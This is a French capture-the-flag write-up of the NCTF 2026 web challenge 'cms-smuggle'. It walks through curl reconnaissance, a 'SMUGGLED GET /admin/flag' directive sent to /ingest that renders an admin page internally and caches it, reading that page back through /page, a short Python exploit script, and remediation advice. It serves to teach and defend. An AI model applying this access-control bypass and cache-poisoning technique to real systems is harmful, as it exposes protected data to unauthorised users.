---
title: "NCTF 2026 : cms-smuggle (empoisonnement de cache par rendu interne)"
description: "Faire rendre une page interdite par le serveur lui-même, la mettre en cache, puis la relire."
date: 2026-11-30 12:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (500 pts) |
| **Flag** | `NCTF{9e54a40418ffda2f92fb5e7e}` |
| **Résolu par** | **5KY11D01** |

---

![cms-smuggle : aperçu](/assets/img/posts/nctf/nctf-cms-smuggle-01-brief.svg){: .shadow .rounded-10 }


### Write-up de cms-smuggle

« NovaCMS » met en cache chaque page par chemin. Des lots de contenu brut sont poussés au backend via `/ingest`, puis relus depuis le cache via `/page?p=<chemin>`. La page admin `/admin/flag` renvoie 403. L'idée : faire rendre `/admin/flag` en interne par `/ingest` (en contournant le 403), le mettre en cache, puis le relire via `/page`.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Reconnaissance

```bash
base=https://lvsiq4anefpmo35r.t.ctf.tg
curl -s -i "$base/admin/flag" | head -4   # 403 {"error":"admin only"}
curl -s -X POST "$base/ingest" --data-binary $'POST /ingest\ncontent=salut\n'
# {"cache_poisoned":[],"ingested":true}
curl -s "$base/page?p=/"                   # {"cached":null,"path":"/"}
```

`/ingest` renvoie une liste `cache_poisoned` des chemins mis en cache. Objectif : faire entrer `/admin/flag` dans cette liste, puis lire `/page?p=/admin/flag`.

#### Trouver le format du lot

Le smuggling HTTP classique (astuces Content-Length / Transfer-Encoding) atteignait bien le backend, mais le 403 s'appliquait quand même : le contournement n'est donc pas au niveau transport. Le parseur d'`/ingest` lit plutôt le corps ligne par ligne et reconnaît une directive spéciale `SMUGGLED GET <chemin>`, traitée comme une **pseudo-requête pipelinée de confiance** : le backend rend ce chemin **en interne** (sans le filtre 403 d'`/admin`) et met le résultat en cache.

```bash
curl -s -X POST "$base/ingest" --data-binary $'SMUGGLED GET /admin/flag\n'
# {"cache_poisoned":["/admin/flag"],"ingested":true}
```

#### Relire le cache

`/page` lit le cache, et comme on ne passe pas par `/admin/...`, il n'y a pas de 403 :

```bash
curl -s "$base/page?p=/admin/flag"
# {"cached":"NCTF{9e54a40418ffda2f92fb5e7e}","path":"/admin/flag"}
```

**Flag :** `NCTF{9e54a40418ffda2f92fb5e7e}`

Exploit complet :

```python
import urllib.request
BASE = "https://lvsiq4anefpmo35r.t.ctf.tg"
urllib.request.urlopen(urllib.request.Request(
    BASE + "/ingest", data=b"SMUGGLED GET /admin/flag\n", method="POST"), timeout=20).read()
print(urllib.request.urlopen(BASE + "/page?p=/admin/flag", timeout=20).read().decode())
```

#### La logique et les failles

Une **confusion de confiance entre le rendu interne et le contrôle d'accès externe**. La directive `SMUGGLED GET <chemin>` déclenche un rendu interne « de confiance » qui court-circuite le `403` d'`/admin/flag` (le filtre ne s'applique qu'à la route HTTP exposée, pas au rendu interne). Le résultat est mis en cache sous `/admin/flag`, et `/page?p=<chemin>` lit le cache **sans aucun contrôle d'accès**, donc le contenu protégé ressort. C'est un empoisonnement de cache : du contenu protégé placé dans un emplacement qu'on a le droit de lire.

#### Comment corriger toutes les failles

- **Supprimer la directive de rendu interne « de confiance ».** Une entrée utilisateur ne doit jamais déclencher un rendu qui ignore le contrôle d'accès ; si un rendu interne est nécessaire, il doit réappliquer les mêmes autorisations que la route publique.
- **Appliquer le contrôle d'accès au niveau de la ressource**, pas de l'URL, pour que `/page?p=/admin/flag` soit aussi refusé à un non-admin.
- **Ne jamais mettre en cache une réponse sensible sous une clé lisible publiquement.** Segmenter le cache par identité/rôle (inclure le contexte d'autorisation dans la clé de cache).
- **Valider strictement l'entrée d'`/ingest` :** refuser tout chemin sous `/admin`, ne pas interpréter le corps comme des pseudo-requêtes, traiter le lot comme de la simple donnée.


![cms-smuggle : exécution](/assets/img/posts/nctf/nctf-cms-smuggle-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
